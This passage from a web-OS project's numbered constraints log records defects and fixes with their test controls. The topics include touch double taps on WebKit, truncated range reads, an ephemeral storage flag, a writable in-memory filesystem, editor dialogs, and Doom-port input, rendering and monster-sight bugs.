    gesture. That control is POSITIVE and MUST move nothing. `--control webkit-no-count` drops both
    counters and is the reader's own world; it must take the double tap down, and it is what stops
    the positive control from being a control that cannot fail.

    **The same defect was in the shell one layer out, and reading the fix is what found it.**
    `src/wm/window.mjs` binds maximize and restore to `dblclick` on the caption, under a comment
    saying "the browser already owns the timing, and a hand-rolled one would be a second definition
    of how fast is fast" — true of the engine it was written against and false of WebKit, which
    synthesises no `dblclick` from a touch double tap. So that gesture was dead on iOS too, and no
    clause anywhere named it. `wireLongPress` now carries its own `TapCounter` and DISPATCHES a
    `dblclick` on the element, so the caption's listener stays the one definition of what the
    gesture DOES and `src/wm/touch.mjs` keeps deciding only what it IS. The engine's own `dblclick`
    is swallowed beside it, one-shot and capture-phase, for the reason the compatibility click is
    (constraint 381): where an engine does send one it arrives after `touchend`, so the gesture
    would toggle twice and a reader would see nothing happen — the failure that looks exactly like
    the one being fixed.

    **The toggle is asserted in both directions, and the second one was a cleanup first.** The
    restore reused the coordinates taken before the window maximized, and a maximized frame's
    caption is not where a floating one's was, so it silently did nothing and every later clause was
    aiming at a maximized window by accident. A gesture that has to be undone is a gesture worth
    asserting. The clause also runs AFTER the caption's menu clauses: driven before them, the four
    taps left the frame restored to a box the following hold no longer landed on, and two clauses
    went red over a menu that was fine.

    **Three rig defects were found by this one clause, and all three are the same shape**: a
    reading the harness could not see. `STATS` in `bench/m35-touch/probe.py` is a curated
    projection of the host's counters, so `touchTaps`, `touchDoubles` and `touchCaptionDoubles`
    each read as 0 until they were added to it — a clause over a counter the rig does not carry is
    a clause over a constant. And the readings dump is cut at 4000 characters, which is past where
    the caption's own reading sits, so a red clause printed no evidence at all; it is printed on
    the summary line now.

    **And a critic found a third instance, one CSS pixel wide.** The on-screen keyboard's helper is
    a 1x1 px textarea at the client's own (0,0) with `opacity: 0` and `z-index: 1`. Opacity does not
    take an element out of hit testing and a positioned element paints above a static canvas, so
    that pixel belonged to the helper in every window — for a MOUSE as well as a finger, and on the
    desktop it is inside the first icon cell. `pointer-events: none` closes it and costs nothing,
    the helper being reached only by `.focus()`, which is programmatic. **No gesture clause in this
    milestone could have found it**, because every one of them aims at a midpoint; the clause that
    does reads `elementFromPoint` at the helper's OWN rect, since the body carries a border and the
    content corner is not the border-box corner — aiming at the body's (0,0) hits the border and
    proves nothing.

    **The spacing a gate drives is a claim about a hand.** The superseded clause tapped one pixel
    twice 70 ms apart. No finger makes that gesture, and the figure was not chosen — it was the
    first number that worked. It now drives 200 ms and 3 px, and the whole range was measured
    rather than assumed: 90 to 400 ms of contact and up to a 300 ms gap all open, 450 ms does not.

391. **A read that filled its own request is not a read of the whole object, so a mount that wants
    a file MUST say so and the read MUST be refused when bytes remain.** `READ_CEILING` was 1 MiB
    and `/usr` is an eager mount, so the 7,345,679 B WAD mounted as exactly 1,048,576 B with the
    provider reporting `ok: true`, 120 entries and nothing raised anywhere. **Every response was
    correct.** The 206 served exactly the interval its `Content-Range` promised, and what it
    promised was a prefix.
    **The test that existed was the right test for the wrong question.** `servedLengthOf` compares
    a body against its own header's interval, which is what catches a response rewritten in flight
    (385), and it discards the `/total` field — so nothing on the read path could see the object
    going on past the window. The only reader of the total was `fetchBuildManifest`'s digest test,
    which runs solely over a tree carrying a build manifest; this repository carries none
    (`BUILD.ABSENT`), so locally there was no second reader at all.
    **Intent is a parameter and cannot be inferred from the bytes.** `probeProvider` legitimately
    asks for 64 B of a 4,096 B object and slices, and those bytes are indistinguishable from a
    truncated file. The first fix guarded both paths unconditionally and turned
    `bench/range-optional/mangled-206.mjs` red on its own recovery, 8 of 12. So `wantWhole`
    defaults to false and is passed true by `readRetrying` in `src/kernel/providerfs.mjs` alone,
    and `bench/range-optional/read-ceiling.mjs` carries two clauses asserting a windowed read is
    still answered on both the 206 and the 200 path, so the over-refusal cannot come back.
    **Both paths need the guard and they cannot share an expression.** `readRange` reads the total
    off `Content-Range`; `sliceWhole` has no header to read and compares the slice's end against
    the body it was handed. The 200 path is the one the deployed origin takes (347), so a guard on
    the 206 alone would have left the product in exactly the world that shipped.
    **The ceiling is now 8 MiB and every provider's `maxObject` is strictly above it**, asserted in
    a loop at module load placed BELOW the constant's declaration, because the obvious home beside
    `PROVIDERS` is 600 lines above it and reads the binding in its temporal dead zone (301).
    `scripts/publish.py` parses the ceiling out of the kernel rather than restating it and refuses
    to assemble a build whose manifest names a file above it, so a map that will not mount is
    refused at publish rather than at a reader's boot.
    **One world is still unbuilt, and it is the deployment's own.** The deployed origin is BOTH
    cacheable and range-ignoring, so a cache replay there answers a mount's ranged request with a
    plain 200 and `sliceWhole` is the code under test. Nothing in the tree builds that pair.
    `bench/range-optional/read-ceiling.mjs` covers the guard's arithmetic on both paths with a
    control per path, under node; `bench/shell-landing/warm-cache.py` covers a cache replay but
    serves 206 deliberately, because a 206 reaching the kernel from a non-206 origin is that rig's
    whole subject — so it exercises the `readRange` guard and never this one. Measured 2026-12-14
    on this branch: 8 of 8 clean, both loads `state: done` with three windows, no refusal and no
    short read, which is a correct cached 206 not firing a guard rather than this guard being
    reached at all.
    **The mechanism is one line and the clauses are not.** `Handler.ranges` is a class attribute in
    `scripts/serve.py` exactly as `cacheable` is, so a rig can set `serve.Handler.ranges = False`
    the way `warm-cache.py` already sets `serve.Handler.cacheable = True`. What is owed is a mode
    with its own clauses and its own control, and it is owed rather than written because the guard
    cannot fire from a published build: `end` is `min(body.length, offset + READ_CEILING)`, so it
    needs an object above 8 MiB and publish refuses one. That makes this verification depth rather
    than a live defect, and it MUST NOT be reported as the latter.
    **So the fixture is the hard part and the wiring is not.** The mode MUST serve an object
    actually above the ceiling, or `end === body.length` and the refusal never runs — a mode whose
    objects are all under 8 MiB passes having exercised nothing, which is the same shadowing that
    cost this work a `scripts/publish.py` control one layer out. Publish refuses to assemble such
    an object, so the rig MUST mint one itself and MUST say in its reading that it did. A clause
    MUST assert the guard was reached and not merely that nothing refused.

392. **A manifest row is the base's shape, and two pages restate that shape by hand, so adding one
    directory to `/usr` breaks a check that mentions neither the directory nor the file that added
    it.** Measured 2026-12-14: `src/share/doom/doom1.wad` is one new row in `USR_ENTRIES`, it
    introduces one new path component, and the full suite went from 38 of 38 to 36 of 38 with both
    failures in milestones that have nothing to do with the map.
    **The two break in different shapes, which is why one fix does not suggest the other.** `m19a`
    counts: `BASE_DIRS_DEEP` was 8 and the seed's own recursive verify reported 9 missing
    directories, so the clause asserting the base is absent from a fresh home failed on the count
    rather than on the absence. `m10` indexes: `SHARE_ROWS` lists `/usr/share`'s entries so a row
    can be picked by name, `doom` sorts second, and `logo.rgba` moved from index 2 to index 3 — so
    the drag took `logo.png` and three clauses about a raw bitmap were answered by a 16x16, 146 B
    PNG the viewer has no decoder for.
    **Both failed loudly and both named the cause in their own readings**, which is what the
    existing shapes were built for. `m10`'s list is by name against a literal index for exactly this
    reason and its comment says so; `m19a` reads `dirsMissingCount` rather than a diagnostic list
    truncated at 8, which M32 changed when the eighth directory sat on the cap and recorded that a
    ninth would pass against a stale constant. The ninth directory is this one.
    **Neither constant is derivable from the page that holds it.** `files` publishes its rows only
    in the account it returns on exit, which is after the drag, and a seed's verify runs inside a
    process. So the restatement stays, and what this entry buys is the address of both copies: a
    manifest row that adds a path component MUST be followed by a read of `BASE_DIRS_DEEP` in
    `www/m19a.html` and `SHARE_ROWS` in `www/m10.html`.

393. **A modifier is not a key whose release has to be waited for, so Doom's run and strafe are
    exact over an ABI that carries no key release — and a control bound to nothing is
    indistinguishable from one bound and ineffective.** Constraint 389 is right that a held
    DIRECTION cannot be read: there is no release record, so a program cannot tell a key still down
    from one pressed once. The error was extending that to `key_speed` and `key_strafe`. A modifier
    does not need a release because it rides the `mods` word of the very event it modifies, so
    `WMOD_SHIFT` and `WMOD_ALT` arrive with the arrow press and are not a second event at all.
    **What shipped was a keymap row bound to nothing.** `KEYMAP` in `src/bin/doom.mjs` carried
    `run: []` for a whole milestone, and `src/doc/doom.txt` told the reader that run and the
    Alt-strafe were unavailable because "a modifier held across a press cannot be read without a
    release". That sentence was false when it was written. The symptom was not an error: a player
    reported the game felt slow, which is what an unbound speed key feels like from the outside.
    **Alt replaces the turn rather than modifying it**, which is `g_game.c`'s own behaviour: with
    `key_strafe` held the turn keys become strafe keys, so there is no sense in which a turn also
    happened. The substitution therefore belongs in `intentFor` and not in `applyAction`, or every
    caller would have to remember the swap.
    **One default cannot be honoured and is labelled rather than quietly rebound.** `key_fire` is
    right Ctrl pressed ALONE, and `src/abi.mjs`'s keysym table has no row for a bare modifier, so
    a Ctrl press on its own reaches a process as nothing. Fire is on SPACE and use is on `e`, and
    the manual page says which defaults they stand in for — `src/wm/chords.mjs`'s precedent for a
    gesture this shell may not have (312).
    **Adding a keysym row for a bare modifier would not recover Ctrl, and the reason is not the
    keysym table.** `bytesForKey` has already spent the modifier: with Ctrl held, a one-character
    key becomes a C0 control byte, which is where Ctrl-C's 0x03 comes from and what `ISIG` raises
    SIGINT on (106). So a fire bound to Ctrl turns every letter binding into a byte `tokenOf`
    answers `""` for — `w` arrives as 23, `a` as 1 — while `,`, `.`, the digits and SPACE return
    null and are dropped in the page before they reach any process. Moving and shooting at once
    would work on the arrows and nowhere else, and it would fail by doing nothing, which is this
    constraint's own defect. C0 overlaps the program's named tokens too: `Ctrl-I` is byte 9 and
    reads as TAB, `Ctrl-[` is 27 and reads as ESC. A second blocker sits behind that one —
    `MOD_TOKENS` already owns the strings `SHIFT`/`CTRL`/`ALT`/`META`, so a keysym token spelled
    `CTRL` would collide with the modifier namespace `isModToken` and `bindRefusal` read.
    **The mouse is the half the missing release never reached, and it was being dropped on the
    floor.** The event loop read `ev.type !== WEV_KEY` and skipped everything else, so no pointer
    event had ever reached the program. A pointer event carries a POSITION rather than a held
    state, so a turn taken from the delta between two samples needs nothing the ABI does not
    already send. Coalescing is the right setting for it and not a hazard: `Window.pushPointer`
    merges by replacing the TAIL, while `push` drops the NEWEST record when the ring is full, so
    for a program turning motion into a camera angle the record lost without coalescing is the most
    current one — 500 appended moves drop 247 and tail-replaced drop 0 (`bench/m19-hover/`, 223).
    **A `WPTR_LEAVE` record is not a sample.** Its `a`/`b` are not a position (304), so a sampler
    that reads one turns the view by the distance from the last real point to a field that is not a
    coordinate. `lastPointer` is cleared on a leave, which makes the next real event a baseline.
    **A finger gets none of this, by construction and correctly.** `WinHost.#wireTouch` suppresses
    `pointermove` in the capture phase while a touch gesture is a scroll (`stats.touchSuppressed`),
    because a finger has exactly one drag and the window body spends it on scrolling (367, D48). So
    continuous movement from pointer motion is mouse-only, a touchscreen reader's route to turning
    is the wheel or the keys, and a clause asserting motion-driven movement under touch emulation
    would go red over a product behaving as designed.
    `bench/m37-doom/controls.mjs` is the gate, with five controls. `no-run` is the tree as it
    shipped and moves the run ratio alone; `mouse-absolute` turns from the pointer's absolute x
    rather than the delta, which still moves the view when the mouse moves and so is invisible by
    playing.

394. **The window ABI carries a key release, opt-in per window, and 389's deferral is lifted.**
    Constraint 389 recorded that a press arrives and a release does not, so a held direction cannot
    be read, and declined to fix it: "a released key is a fact every program would then have to
    handle and no other program needs it yet." That reason is what shapes the fix rather than an
    argument against it. A release is `WMOD_RELEASE` on an ordinary `WEV_KEY`, and a window is sent
    one only if it set `WINF_KEY_RELEASE` on `win_create` — so `sh`, `files` and `editor` are
    unaffected by construction and not by review.
    **The flags word already existed and nothing could set it.** `win_create`'s signature has read
    `(w, h, owner, flags, x, y, title)` since M7, the handler never read A3, and
    `src/libos/syscall.mjs`'s `winCreate` passed a literal 0 in that slot — so the extension point
    was documented, reachable by the kernel and unreachable by any program. Both halves were
    needed.
    **The gate is the kernel's and not the page's** (226). `src/wm/winhost.mjs` sends every release
    it sees and `WinMgr.feed` drops the ones no window asked for, counted as
    `stats.releasesDropped`. The page holds no per-window policy it would have to be kept in step
    with.
    **A release is not a press and must not be counted as one.** `stats.keys` and `stats.keysyms`
    are what checks read to say how many presses a reader made; counting a release in them doubled
    every figure, and `m18` failed asserting a process saw two keysyms while the page's own counter
    read four — over a process that correctly saw two. The releases have their own counter.
    **What it closes, measured.** Three attempts at smooth movement failed before this because a
    hold had to be inferred from the platform's key repeat (393). A platform repeats only the last
    key pressed, so a second held direction expired while the first was still down: walking and
    turning at once was impossible by construction, which is what a reader reported after each
    attempt. `bench/m37-doom/controls.mjs` now asserts two directions held together produce two
    thrusts a tic, and that releasing one leaves the other held. The repeat machinery stays as the
    fallback for a window that did not ask, with `--control hold-without-a-repeat` on that path.

395. **A deployed reader's edits must not outlive their tab, so the build chooses the storage
    device and the flag is a file the publisher writes rather than one it rewrites.** Asked for:
    *"instead of having the save be persistent, when saving changes they should all just be in the
    local browser. on reload it should reset. only when an admin/edit flag is enabled will saves be
    persistent."* The device already existed — 364 built the ramdisk for a browser that refuses the
    OPFS sync handle — so this adds no storage code at all. `cfg.ephemeral` is asked in
    `src/kernel/kernel.mjs` BEFORE `syncHandleWorks`, because the probe is the thing that touches
    OPFS and an ephemeral boot must not: a reader who is told their session will be forgotten and
    whose volume is opened anyway has been told something false.
    **THE FLAG IS GENERATED AND THE REPOSITORY HAS NO COPY, which is forced by a clause that was
    already there.** The first design rewrote `export const EPHEMERAL = false` to `true` inside a
    published copy of a repository file. `scripts/publish.py`'s own header says every published file
    is copied byte for byte and no path inside one is edited, and
    `theServedBytesAreTheRepoBytes` in `bench/m30-endpoint/probe.py` asserts exactly that — so the
    rewrite would have shipped and then reddened a clause about something else, which is the worst
    available order for finding it out. `_headers` and `/build.json` already show the shape a
    generated file takes here, and `BUILDCONF_AS` joins them. `GENERATED_AS` is the one list the
    closure walker and the byte-identity clause both read, so a fourth generated file needs no
    second edit.
    **THAT FIXES THE POLARITY AND COSTS THE FAIL-CLOSED DEFAULT, WHICH IS STATED RATHER THAN
    QUIETLY TRADED.** Absence now means the repository — a developer's tree — and so means
    persistence; presence means a published bundle and means ephemeral. The safer default would be
    the other way round, and it is unavailable: a generated-only file is absent in every local tree,
    so defaulting to ephemeral would make the flag unreachable and the feature a no-op. What guards
    the deployed direction instead is that `publish.py` always writes the file (`--omit buildconf`
    is the one world without it, and it is that gate's own negative control) and that
    `thePublishedBuildIsToldToForgetItsVolume` reads it off the wire of the ASSEMBLED bundle. A
    malformed flag is the one remaining asymmetric case and takes the ephemeral branch.
    **TWO CLAUSES AND NOT ONE, because the file and the device are two readings.** A flag the page
    fetched and failed to pass through leaves `store: 'opfs'` under a correct bundle, with no error
    anywhere and an identical desktop; `theBootedProductForgetsItsVolume` reads
    `report.seed.store`, which is the kernel's own answer. `--control omit-buildconf` moves exactly
    those two and nothing else — the world boots, mounts every tree and draws every icon, which is
    the whole reason this defect would have shipped unnoticed.
    **WHAT IT COSTS, MEASURED AND UNMEASURED.** An ephemeral volume takes 364's inline storage edge,
    so a deployed reader loses the I/O worker's head-of-line protection (constraints 58, 59). Those
    figures were taken against OPFS flushes — a 260 µs `flush()` against a 5 µs write — and a
    ramdisk performs none, so they are an upper bound and the ramdisk's own contention cost is
    **not measured**. `STORE.quota` is `null` on RAM (364), so `df` draws `-` and a runaway write
    grows tab memory with nothing to refuse it.
    **AND IT BREAKS ONE EXISTING PROBE'S POSITIVE CONTROL, WHICH IS A REFUSAL AND NOT A CLAUSE.**
    `bench/shell-landing/firefox-storage-mode.py` asserts `aDefaultProfileIsOnOpfs` as its declared
    positive control — without it, a machine that can never get a handle reads as every mode being
    the cause — and its own header documents `--url https://nickchafy.com/`. Against a published
    build the kernel forces the ramdisk before the probe runs, so that control goes red for a reason
    that is not a storage mode, while the two refusing-mode clauses pass HAVING MEASURED NOTHING:
    `ram` is the answer in every profile there. That is the *positive control that reached nothing*
    species. The probe now reads `report.ephemeral` and refuses the run outright, because a harness
    must fail when it cannot reach what it was pointed at — a clause would have been one more
    verdict about a device the run could not see. `bench/m19a-seed/probe.py` and `check_m2` remain
    exposed the same way and are recorded against 364, unchanged. Found by a critic.

396. **A dialog that is a text pane inside a glass frame is the one window in this shell that does
    not look like the shell, so the editor's two dialogs draw display lists — and the second one's
    `win_menu` anchor changes unit when it is surfaced.** Asked for: *"i want to make the save
    prompt for text editor in web-os to follow the same aesthetic as the desktop+window pane
    aesthetic, insteado f just text."* Both dialogs wrote bytes with `fs.write`, which the page
    rendered with `src/wm/terminal.mjs` — a white monospace pane behind Aero chrome, beside a
    document that had been a display list since M29.
    **`win_surface` IS A ONE-WAY DOOR, so the text write is GONE and not kept beside the drawing.**
    `Window.writeCells` answers -EINVAL once a window has a surface (`src/kernel/wins.mjs`), so a
    dialog cannot be half-converted: a `fs.write` left in place is an errno nobody reads.
    **THE ANCHOR IS THE WHOLE OF WHAT SURFACING COST THE SAVE AS DIALOG.** `win_menu` takes surface
    px for a surfaced window and CELLS for a text one (248). The text version found its own type
    line by searching the written block for its label and used that index as the row — derived, so a
    moved line could not move the popup. The surfaced version derives it the same way from a
    different source: `saveAsBoxes` is the one definition of where the type FIELD is, and the popup
    opens at that field's bottom-left corner. **Nothing raises when this is wrong** — the kernel
    opens a correct popup, with the right rows and icons, over the name a reader is typing — so
    `--control anchor-on-the-name-row` in `bench/m29-editor/probe.mjs` is the gate, and it moves
    `sa-anchor` while leaving `sa-rows` intact.
    **A REPAINT REPLACES AN APPEND, AND THAT CHANGES WHAT A REFUSAL IS.** The text dialog grew
    downwards: nine call sites wrote `["", "  <why>", ...saveAsField()]`, adding the message and
    re-writing the field under it, and `top` tracked how far the type line had slid. A surface has no
    transcript, so a refusal is `saveAs.note` — one line, replaced — through one `noteSaveAs`.
    **TWO STALE BOOLEANS, ONE FIXED PER DIALOG, AND THE SECOND WAS FOUND BY LOOKING FOR THE FIRST
    AGAIN.** `isDialog` and `isSaveAs` are taken once per drained batch, and `answerAsk`/`closeSaveAs`
    set their object to null — so the rest of the batch still entered the branch and dereferenced it.
    The exception escapes `run` and kills the process, so the answer meaning *keep editing* destroyed
    the editor and the unsaved document. `bench/m9-modal/shell.py --batch-refusal` races the close
    dialog's and fires 2 of 3; `--save-as --batch-refusal` races this one and fires **3 of 3**,
    measured, four frames down to one. The difference is the dereference: on the Save As dialog every
    printable byte behind the answer reaches `saveAs.stem`, where only some batches reach
    `dialog.focus`. **A green run of either is weak evidence and a red one is conclusive.**
    **AND `DLT_ELLIPSIS` IS NOT IMPLEMENTED, measured, which is why the program cuts its own runs.**
    `src/wm/surface.mjs`'s `DL_TEXT` branch reads `a5` only as a line width and `fillText`s the whole
    string, so a run handed a `maxWidth` overflows its box in silence. `fitMono` is the program doing
    the cut, `--control ellipsis-trusted` is the world that trusts the flag, and
    `src/bin/files.mjs` still trusts it — recorded here rather than fixed, because the real fix is
    implementing `a5` in the renderer.
    **AND THE ANCHOR'S UNIT WAS WRONG IN THE FIRST CUT OF THIS CHANGE, WITH A CLAUSE AND A CONTROL
    BOTH WATCHING IT.** `saveAsBoxes` answers in CSS px; `win_menu` takes surface px. The painter
    passed the corner through unconverted, so the popup opened at HALF the offset on this project's
    own dpr 2 — about 45 px above the field, over the title and the folder row — and nothing raised,
    because the kernel opens a correct popup at a point nobody is looking at. The clause could not
    see it: it read `saveAsBoxes`, which is CSS px and CORRECT in both worlds, and
    `anchor-on-the-name-row` re-implemented the bend against that same pure function. **What closes
    it is making the CONVERSION a published function** — `saveAsMenuAt(w, h, scale)` — and scoring
    it at more than one ratio, since `Math.round(v * 1)` is `v` and the two worlds are identical at
    dpr 1. `--control menu-anchored-in-css-px` is that world and it throws if it differs from the
    correct answer at scale 1, which is the control on the control. **A clause over a pure CSS
    geometry cannot gate a value that crosses into another unit**, and that is the general form.
    Found by a critic, not by a run.
    **A SECOND DEFECT OF THE SAME CLASS SAT BESIDE IT: `const sym = ev.a | 0` SHADOWED
    `keysymOf(ev)`.** A keysym record carries `ev.a === 0` and the symbol in `ev.c` (`src/abi.mjs`),
    and the branch is only entered when `keyBytesOf` came back empty — so the local was always 0,
    `step` was always 0, and Left/Right moved the Save As ring NOWHERE while the close dialog's
    identical pair worked. Nothing threw and nothing drew wrong; two documented keys were simply
    inert. Also found by a critic.

397. **On an ephemeral build the provider-backed mounts are writable in memory, so a reader can
    break the system and get a pristine one back by reloading. `/proc` and `/dev` are not, and
    writability is the MOUNT's property and never the class's.** Asked for: *"i would prefer if the
    entire filesystem is editable by the user"*, *"even if it breaks things. this allows the user to
    play around and see what happens when things are changed"*, *"and then on reload it is fixed"*.
    The reader's own report was a Save As that could not escape `/usr/doc`: the dialog derives its
    folder from `savePath` and offers no way to change it, and `nameFault` refuses a `/` on purpose
    so the folder line cannot say something untrue — so on a read-only file it is a dead end by
    construction. It adds no storage code and no syscall: `/usr`'s bytes were already fully resident
    (constraint 78), so making them writable is handing the filesystem the tree it already reads, as
    a BACKING STORE.
    **THE FLAG IS `cfg.ephemeral` AND NOT `ramMode`, and that is what makes it shippable.**
    `cfg.ephemeral` is 395's generated flag, `BUILDCONF_AS` — absent in the repository, present in a
    published bundle — so the registered suite mounts `MNT_RO` exactly as before and roughly twenty
    existing EROFS expectations stand unedited, across `m19a`, `m20`, `m22`,
    `bench/m3-provider/probe.mjs` and `bench/m5-sh/program.mjs`, plus four negative controls whose
    `Expect(held=..)` partitions would otherwise be wrong. `ramMode` is the wrong flag twice over: it
    is also set by a browser that refused the OPFS sync handle (363), and
    `--negative patched-no-opfs` forces it inside the suite, which would have made `/usr` writable in
    a registered control.
    **THREE LAYERS REFUSE A WRITE AND ALL THREE HAD TO BE ADDRESSED**, each independent of the other
    two: the MOUNT's flag (`mountReadOnly`, read at `open`, at every metadata verb and at the path
    `truncate`), the FILESYSTEM (`SynthFS`'s `#mutErrno`, deliberately ahead of the lookup —
    constraint 158), and the DESCRIPTION (`F_SYNTH`'s ops row, which carried no `write` at all, so a
    `write(2)` there answered -ENOSYS and not -EROFS). A change to one alone is invisible: clearing
    `MNT_RO` by itself changes nothing a clause can see, which `scripts/check.py`'s own
    `seed-moves-base` control had already recorded as measured.
    **THE STORE MUST BE THE SAME OBJECT `lookup` AND `list` READ, AND NOTHING CAN CHECK THAT** —
    `lookup` is a closure. `ProviderTree` makes the tree that object and `mountProvider` builds all
    three mounts from it. `--control store-not-the-reader` is the world where it is not: every verb
    SUCCEEDS, a created name cannot be opened, a listing never gains it, and a rename lists under
    neither name. Read-after-write through one fd still works there, which is why a probe that only
    wrote and read one fd back would pass over the whole broken world.
    **A DIRECTORY IS NOW A ROW AND NOT A DERIVATION.** The manifest implies `/usr/lib` from
    `/usr/lib/syscall.mjs`; an empty directory a reader makes is implied by nothing, so the implied
    set is seeded at construction and maintained from then on. Deriving and recording cannot coexist
    — the derivation would delete it on the next read, with nothing raised anywhere.
    **SYMLINK AND LINK STAY REFUSED, WITH EPERM AND NOT EROFS.** The mount is writable, so EROFS
    would name a reason that is not the reason. `SynthFS.lstat` throws EIO on a LINK node
    (constraint 77), so a created symlink would be a name nothing could stat — unreadable rather
    than unwritable — and a tree keyed by name with no inode table (`synthIno` hashes the path)
    cannot express a second link.
    **NOTHING PERSISTS, AND IT TAKES TWO INDEPENDENT FACTS, WHICH IS ITSELF THE FINDING.** A
    provider mount is not `durable`, so `mountOp` answers 0 without journalling — and `SynthFS`'s
    mutators return `null`, which `mountOp` reads as a legal no-op. Either alone suffices, so a
    control on one of them cannot move the no-journal clause; the control has to patch both.
    **MEASURED END TO END, IN TWO ARMS, BECAUSE ONE ARM PROVES NOTHING.** Against the assembled
    bundle: `ctrl-S` on `/usr/doc/doom.txt` answers `[saved 13083 byte(s)]`, `cat` reads the mark
    back in a different process, `mkdir /usr/freshdir` lands and `ls /usr` lists it, `rm` leaves
    `cat: ENOENT` — and after a reload the file is back, the mark is gone and the directory is gone.
    Against the developer tree on the same repo with no `buildconf.mjs`, the same keystrokes answer
    `EROFS — NOT saved` and `mkdir: /usr/freshdir: EROFS`. The second arm is not a courtesy: without
    it the first cannot tell a writable base from a system where nothing is read-only, which is the
    anti-vacuity shape `bench/m19a-seed-firefox/firefox-session.py` already records for the seed.
    **WHAT IT COSTS.** A writable `/usr` adds heap pressure on a volume that has none to spare:
    `STORE.quota` is `null` on RAM (395), so nothing refuses a runaway write, and no byte ceiling was
    added here — one would refuse at one door and not the other. `SynthFS.statfs` still reports no
    blocks, so `df` draws a dash for a filesystem that accepts writes; `fstat` on an open fd reports
    a live size with the open-time mode and times; and `d.rel` goes stale across a rename of that
    name, after which the fd falls back to its open-time snapshot.
    **AND IT MAKES `/etc` WRITABLE, WHICH CONSTRAINT 340 CALLED READ-ONLY FOR A REASON THAT DOES NOT
    APPLY HERE.** 340's argument is about a DURABLE writable `/etc` — it would need `/etc/skel`'s
    provider-served bytes copied into the volume at boot, asking constraint 28's question a second
    time. An in-memory one copies nothing and survives nothing, so 340's clause stands unedited for
    the developer tree and for every persistent build.
    **REJECTED, AND PRICED BEFORE IT WAS REJECTED.** Copying the whole base into the volume at boot
    reuses the seed path and needs no filesystem code, and it costs ~450 ms: 119 files and
    9,372,417 B, scaled from `bench/m19a-seed/results-headless.json`'s `nofsync` phase at
    3.681 ms/file, 247 journal records, and it roughly doubles `/usr`'s resident footprint. The bytes
    are nearly free — all 248 chunks are ~1.24 ms of device write — so the cost is per-file fixed
    overhead and the WAD is not it. Hosting `/usr` on `TmpFS` was rejected separately: its `write` is
    a whole-file copy-on-write, `realpath` would answer -ENOSYS there by `LEXICAL_REALPATH`'s own
    rule, and its `VFS` stamps real mtimes where `www/m19.html` specifies the Date column over `/usr`
    as the unknown mark BECAUSE a provider inode publishes mtime 0.

398. **A monster was drawn at its SPAWN point for the whole of M37, animating and turning, while
    the mobj that could see and shoot the player walked away from it — and 140 clauses held over
    it.** `placeThings` bins THING objects, whose `x`/`y` are the map entry's and never change.
    `addSprites` read the position from the thing and the frame and the facing from `th.mo`, so a
    monster that moved kept a fully animated copy of itself standing where the level put it. The
    live mobj was drawn nowhere at all.
    **Three reader reports are this one line.** An enemy standing idle is the pinned sprite. One
    that cannot be killed is the same sprite, since a shot tests the live position the sprite is
    not at. And being attacked by an enemy nowhere on screen is the mobj, which was never drawn.
    Each was investigated as a separate defect first — the sight test, the REJECT table and the
    fire rate were all measured and two of them corrected — and none of that was the cause.
    **Measured on E1M1**, 400 tics after one gunshot: of 29 monsters, 2 had moved more than 48
    units, by 211 and 317. For one of them, 647 pixels of a frame depend on the live mobj list, and
    the thing's own copy contributed 2 sprites to a frame rendered with that list withheld.
    **A sprite COUNT cannot find this.** The sprite was always in the vissprite list, at the wrong
    coordinates, so a clause counting what a frame draws holds in both worlds. What separates them
    is a frame drawn with the live mobj list WITHHELD, where a monster must contribute nothing: the
    mobj is the only record of where a monster is. `--control sprite-at-spawn` in
    `bench/m37-doom/fight.mjs` is the shipped renderer, and it moves that reading 0 to 2.
    **Withdrawing one thing to price it is the wrong instrument, measured.** The first form of the
    clause removed the picked monster's thing from its bin and compared pixels. The bin holds three
    things of that type and under the broken renderer they draw over each other at the spawn, so
    the removal moved the vissprite count 27 to 26 and changed exactly 0 pixels — a clean reading
    over the defect it was written for, which is the fourth species of inert lever in `CLAUDE.md`
    §Verification arriving by a fifth route. The count over every thing that has a mobj has no such
    hiding place.
    A second fixture error on the way: the viewpoint was chosen by standability alone and landed
    behind a wall, which reads as "the monster is not drawn" and is the fixture's fault, not the
    renderer's. `standOff` asks `sightBetween` for that reason.

399. **Use found only the NEAREST line, so five of E1M1's twenty doors could not be opened and a
    reader ran out of map.** `PTR_UseTraverse` is run against each line a ray crosses, in order of
    distance, and a line with no special does NOT end the search: it asks `P_LineOpening`, stops
    with `sfx_noway` only when the gap is shut — "can't use through a wall" — and otherwise returns
    true, carrying the trace to the line behind it. A special line fires and the traverse returns
    false, which is where one-special-per-press comes from.
    This port took the nearest crossed line and fired or refused it. That is right whenever a door
    is the first thing in front of the player and wrong whenever anything two-sided is nearer — the
    step the door rests on, the edge of its alcove — which in a real map is most of them.
    **Measured** by pressing Use at a standable spot in front of all 20 of E1M1's manual doors:
    20 open with the traverse, 15 without, and 5 of the 20 are reached only by passing a non-special
    line first. `--control use-stops-at-the-first-line` in `bench/m37-doom/specials.mjs` is that
    world.
    **All eight of that file's existing clauses held over it, because every one of them called
    `fireLine` directly.** A door that opens when the engine is told which line to open is a
    different claim from a door that opens when a player presses a key at it, and only the second
    is what a reader does. The clause is `doorsOpenedByUse`, and `tracedPastAnOpenLine` is beside it
    so that the pair reads the TRAVERSE: without the second, the clause still holds in a world where
    every door happens to be the nearest line.
    **The new clause reads its own level, measured.** A level is mutable data shared by every block
    in `readingsOf`, and the block before it leaves a door standing open; over the shared copy the
    clause read 18 of 20, the two shortfalls being doors another clause had already opened.
    A reachability flood was tried first as the instrument and is not one. It answers in sectors,
    and a door's own line has its MIDPOINT inside the shut door sector, which is never standable —
    so asking `sectorAt` at a line's midpoint reports every door on the map as unreachable, which
    is an artefact of the question. `docs/designs/REVIEW-FINDINGS.md`' standing point about proxies
    applies: count what a player does, not where a grid says they are.

400. **A monster did not notice a player standing against it, because the behind-back test lost its
    inner exception.** `P_LookForPlayers` consults the 180-degree arc only beyond `MELEERANGE`:

        if (an > ANG90 && an < ANG270) {
            dist = P_AproxDistance (...);
            // if real close, react anyway
            if (dist > MELEERANGE)
                continue;        // behind back
        }

    This port kept the arc and dropped the distance test, so a player who walked up to a monster
    from its side or its back was standing against something that would never wake. A reader meets
    that as an enemy that stands there doing nothing however close they get, and reported it three
    times.
    **Measured on E1M1**, touching each monster from directly behind it: 25 of 28 notice the player
    with the exception, 1 of 28 without. `--control arc-with-no-melee-exception` in
    `bench/m37-doom/fight.mjs` is that world.
    **Every existing arc clause held over it**, because each asks from IN FRONT or from well
    behind. The defect lives in the overlap of "behind" and "touching", and no fixture stood there —
    a clause per axis does not cover the corner where two axes meet.
